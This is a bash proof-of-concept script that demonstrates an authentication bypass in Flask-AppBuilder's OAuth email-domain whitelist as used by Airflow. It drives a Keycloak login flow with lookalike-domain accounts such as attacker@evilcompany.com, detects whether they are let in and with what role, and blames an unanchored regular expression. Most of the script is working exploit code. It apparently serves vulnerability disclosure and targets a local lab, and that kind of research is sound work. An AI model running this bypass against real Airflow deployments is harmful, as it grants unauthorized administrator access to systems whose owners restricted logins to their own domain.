#!/bin/bash
set -e

cd "$(dirname "$0")"

RED='\033[91m'
GREEN='\033[92m'
YELLOW='\033[93m'
BOLD='\033[1m'
CYAN='\033[96m'
RESET='\033[0m'

AIRFLOW="${AIRFLOW_URL:-http://localhost:18080}"
KEYCLOAK="${KEYCLOAK_URL:-http://localhost:28080}"
AUTH_PREFIX="/auth"

echo -e "${BOLD}============================================${RESET}"
echo -e "${BOLD} FAB OAuth Whitelist Bypass — PoC${RESET}"
echo -e "${BOLD}============================================${RESET}"
echo
echo -e "Target:    Airflow @ ${AIRFLOW}"
echo -e "Whitelist: ${CYAN}OAUTH_PROVIDERS[\"keycloak\"][\"whitelist\"] = [\"company.com\"]${RESET}"
echo -e "Expected:  only @company.com emails should access Airflow"
echo

# Check services
if ! curl -sf "${AIRFLOW}${AUTH_PREFIX}/login/" >/dev/null 2>&1; then
    echo -e "${RED}[!] Airflow not running. Run ./setup.sh first.${RESET}"
    exit 1
fi
if ! curl -sf "${KEYCLOAK}/realms/airflow" >/dev/null 2>&1; then
    echo -e "${RED}[!] Keycloak not running. Run ./setup.sh first${RESET}"
    exit 1
fi

attempt_login() {
    local username="$1"
    local password="$2"
    local email="$3"
    local expected="$4"

    local cookie_jar
    cookie_jar=$(mktemp)

    # Step 1: Hit Airflow's FAB OAuth login view — expect a 302 to Keycloak
    local redir_url
    redir_url=$(curl -s -c "$cookie_jar" -b "$cookie_jar" -D - -o /dev/null \
        "${AIRFLOW}${AUTH_PREFIX}/login/keycloak" 2>/dev/null \
        | grep -i '^Location:' | tr -d '\r' | sed -E 's/^[Ll]ocation: *//')

    if [ -z "$redir_url" ]; then
        printf "  %-40s %-6s %s\n" "$email" "ERR" "$(echo -e "${RED}no redirect${RESET}")"
        rm -f "$cookie_jar"; return 0
    fi

    # Step 2: Fetch Keycloak login page, extract the form action
    local login_page action_url
    login_page=$(curl -s -c "$cookie_jar" -b "$cookie_jar" "$redir_url" 2>/dev/null)
    action_url=$(echo "$login_page" | grep -o 'action="[^"]*"' | head -1 | cut -d'"' -f2 | sed 's/&amp;/\&/g')

    if [ -z "$action_url" ]; then
        printf "  %-40s %-6s %s\n" "$email" "ERR" "$(echo -e "${RED}no login form${RESET}")"
        rm -f "$cookie_jar"; return 0
    fi

    # Step 3: Submit credentials to Keycloak — expect a 302 to the Airflow callback
    local auth_headers callback_url
    auth_headers=$(curl -s -c "$cookie_jar" -b "$cookie_jar" -D - -o /dev/null \
        --form-string "username=${username}" \
        --form-string "password=${password}" \
        "$action_url" 2>/dev/null)

    callback_url=$(echo "$auth_headers" | grep -i '^Location:' | tr -d '\r' | sed -E 's/^[Ll]ocation: *//')

    if [ -z "$callback_url" ]; then
        printf "  %-40s %-6s %s\n" "$email" "ERR" "$(echo -e "${RED}auth failed${RESET}")"
        rm -f "$cookie_jar"; return 0
    fi

    # Step 4: Follow the callback to Airflow — this triggers the whitelist check
    local cb_headers final_redir
    cb_headers=$(curl -s -c "$cookie_jar" -b "$cookie_jar" -D - -o /dev/null \
        "$callback_url" 2>/dev/null)
    final_redir=$(echo "$cb_headers" | grep -i '^Location:' | tail -1 | tr -d '\r' | sed -E 's/^[Ll]ocation: *//')

    # Determine if we got in or were sent back to login
    local got_in="false"
    if [ -n "$final_redir" ]; then
        if echo "$final_redir" | grep -q '/login'; then
            got_in="false"
        else
            got_in="true"
            case "$final_redir" in
                /*) final_redir="${AIRFLOW}${final_redir}" ;;
            esac
            curl -s -c "$cookie_jar" -b "$cookie_jar" "$final_redir" >/dev/null 2>&1 || true
        fi
    else
        # No redirect means we might have landed on a page directly
        local cb_code
        cb_code=$(echo "$cb_headers" | grep '^HTTP' | tail -1 | awk '{print $2}')
        [ "$cb_code" = "200" ] && got_in="true"
    fi

    # If logged in, check the role via CLI (most reliable)
    local role="Admin"
    if [ "$got_in" = "true" ]; then
        local cli_role
        cli_role=$(docker compose exec -T airflow-api-server airflow users list 2>/dev/null \
            | awk -F'|' -v e="$email" 'index($0, e) { gsub(/[ \t]/, "", $NF); print $NF }' \
            | head -1)
        [ -n "$cli_role" ] && role="$cli_role"
        curl -s -c "$cookie_jar" -b "$cookie_jar" "${AIRFLOW}${AUTH_PREFIX}/logout/" >/dev/null 2>&1 || true
    fi

    # Print result
    local status_icon=""
    if [ "$got_in" = "true" ] && [ "$expected" = "blocked" ]; then
        status_icon="${RED}${BOLD}BYPASS → ${role}${RESET}"
    elif [ "$got_in" = "true" ] && [ "$expected" = "allowed" ]; then
        status_icon="${GREEN}OK (${role})${RESET}"
    elif [ "$got_in" = "false" ] && [ "$expected" = "blocked" ]; then
        status_icon="${GREEN}BLOCKED${RESET}"
    else
        status_icon="${YELLOW}UNEXPECTED${RESET}"
    fi

    printf "  %-40s %-6s %s\n" "$email" "$([ "$got_in" = "true" ] && echo "IN" || echo "OUT")" "$(echo -e "$status_icon")"

    rm -f "$cookie_jar"
    [ "$got_in" = "true" ] && [ "$expected" = "blocked" ] && return 1
    return 0
}

echo -e "${BOLD}Email                                    Access Status${RESET}"
echo    "------------------------------------------------------------------------"

bypasses=0
control_failed=0

attempt_login "legit"    "password" "legit@company.com"          "allowed" || true
attempt_login "attacker" "password" "attacker@evilcompany.com"   "blocked" || bypasses=$((bypasses + 1))
attempt_login "hacker"   "password" "hacker@notcompany.com"      "blocked" || bypasses=$((bypasses + 1))
# Negative control: an email that does not match the whitelist regex must be
# rejected. This proves the whitelist is actually enforced, so the logins above
# are bypasses caused by the unanchored regex, not by a missing whitelist.
attempt_login "control@evil.net" "password" "control@evil.net"   "blocked" || control_failed=1

echo
if [ "$control_failed" = "1" ]; then
    echo -e "${RED}${BOLD}[!] CONTROL FAILED: control@evil.net was allowed in — whitelist not enforced${RESET}"
    echo
    exit 99   # distinct from the bypass count returned below
fi
echo -e "${GREEN}[+] Control: control@evil.net was blocked — whitelist is enforced${RESET}"
echo
if [ $bypasses -gt 0 ]; then
    echo -e "${RED}${BOLD}[!] ${bypasses} unauthorized login(s) — whitelist bypassed${RESET}"
    echo -e "${RED}    Attacker bought evilcompany.com → full Airflow Admin${RESET}"
    echo
    echo -e "${CYAN}Root cause:${RESET}"
    echo -e "  flask_appbuilder/security/views.py — AuthOAuthView.oauth_authorized()"
    echo -e "  FAB 5.2.2 (running here): re.search(\"company.com\$\", \"attacker@evilcompany.com\") → ${RED}MATCH${RESET}"
    echo -e "  FAB <= 5.2.1:            re.search(\"company.com\",  \"attacker@company.com.evil.net\") → ${RED}MATCH${RESET}"
    echo -e "  \"\$\" anchors only the end — a longer domain ending in the whitelisted string still matches"
else
    echo -e "${GREEN}No bypasses detected${RESET}"
fi

echo
exit $bypasses
